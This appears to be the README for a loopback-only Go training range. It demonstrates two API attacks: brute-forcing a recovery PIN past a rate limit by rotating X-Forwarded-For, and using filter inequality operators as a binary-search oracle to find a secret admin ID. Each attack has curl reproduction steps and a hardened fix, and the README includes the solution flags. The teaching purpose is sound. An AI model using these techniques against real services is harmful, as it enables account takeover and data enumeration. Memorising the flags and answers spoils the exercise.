# Chapter 28 Practice Range: API Recon & Abuse at Scale

A standalone, loopback-only Go environment reproducing the two major classes of API reconnaissance and abuse vulnerabilities:
1. **Token Bucket Rate Limit Bypass via IP Header Spoofing** (`POST /v0/api/recover/verify` vs `POST /v1/api/recover/verify`)
2. **Filter Comparison Binary Search Oracle** (`GET /v0/api/account/filter` vs `GET /v1/api/account/filter`)

The target listens strictly on `127.0.0.1:8628` and blocks non-loopback clients.

---

## Quick Start

```bash
# 1. Run the test suite
go test -v .

# 2. Run the automated exploit proof-of-concept
bash run.sh

# 3. Or run the server manually
go run ./cmd/range
# Running on http://127.0.0.1:8628
```

---

## Challenge Overview

### Challenge 1: Token Bucket Rate Limit Bypass via IP Header Spoofing
- **Vulnerability (`POST /v0/api/recover/verify`):**
  The password recovery PIN verification handler enforces a limit of 5 failed attempts per client identifier before locking out the request with `HTTP 429 Too Many Requests`. However, the server trusts client-provided headers (`X-Forwarded-For` or `X-Real-IP`) to identify the client IP.
- **Exploitation:**
  By rotating the `X-Forwarded-For` header on each request (or after every 5 attempts), an attacker resets the token bucket counter. This allows brute-forcing the 3-digit recovery PIN (`742`) without lockout, unlocking:
  ```
  FLAG{x_forwarded_for_rate_limit_bypass_7721}
  ```
- **Defense (`POST /v1/api/recover/verify`):**
  The hardened v1 handler completely ignores client-supplied HTTP headers and keys rate-limiting buckets strictly on the TCP transport address (`r.RemoteAddr`). For IPv6 addresses, it aggregates prefixes into `/64` CIDR blocks to prevent ephemeral interface ID rotation.

---

### Challenge 2: Filter Comparison Binary Search Oracle
- **Vulnerability (`GET /v0/api/account/filter`):**
  The directory filter endpoint exposes relational inequality operators (`?id_gt={probe}`). While the endpoint suppresses full record dumps for bulk queries and returns only boolean match status (`{"matched": true, "count": N}`), this creates a side-channel binary search oracle over the identifier space.
- **Exploitation:**
  Using binary search across the `usr_sec_0000` to `usr_sec_9999` space (~13 requests), an attacker identifies the exact secret admin ID: `usr_sec_9941`. Querying `GET /v0/api/account/filter?id=usr_sec_9941` then reveals the full account record containing:
  ```
  FLAG{binary_search_filter_oracle_extracted_5502}
  ```
- **Defense (`GET /v1/api/account/filter`):**
  The hardened v1 handler disallows inequality operators (`id_gt`, `id_gte`, `id_lt`, `id_lte`) on unique identifier fields, rejecting them with `400 Bad Request: range operators disallowed on identity fields` while permitting exact identity lookups (`?id=...`).

---

## Step-by-Step Manual Reproduction

### 1. Test Rate Limit Lockout & Bypass
```bash
# Attempt 5 incorrect PINs from IP 198.51.100.1
for i in {1..5}; do
  curl -s -X POST http://127.0.0.1:8628/v0/api/recover/verify \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 198.51.100.1" \
    -d "{\"pin\":\"00$i\"}"
done

# Attempt 6 from the same IP returns HTTP 429
curl -i -X POST http://127.0.0.1:8628/v0/api/recover/verify \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 198.51.100.1" \
    -d '{"pin":"742"}'

# Rotate X-Forwarded-For to bypass the rate limit
curl -s -X POST http://127.0.0.1:8628/v0/api/recover/verify \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 198.51.100.2" \
    -d '{"pin":"742"}'
```

### 2. Binary Search Oracle Exploitation
```bash
# Query filter oracle with probe
curl -s "http://127.0.0.1:8628/v0/api/account/filter?id_gt=usr_sec_5000"
# -> {"count":1,"filter":{"field":"id","id_gt":"usr_sec_5000","id_lt":"","prefix":"","role":""},"matched":true}

# Fetch resolved secret admin account
curl -s "http://127.0.0.1:8628/v0/api/account/filter?id=usr_sec_9941"
```

### 3. Verify Flags
```bash
curl -G http://127.0.0.1:8628/verify --data-urlencode "flag=FLAG{x_forwarded_for_rate_limit_bypass_7721}"
curl -G http://127.0.0.1:8628/verify --data-urlencode "flag=FLAG{binary_search_filter_oracle_extracted_5502}"
```
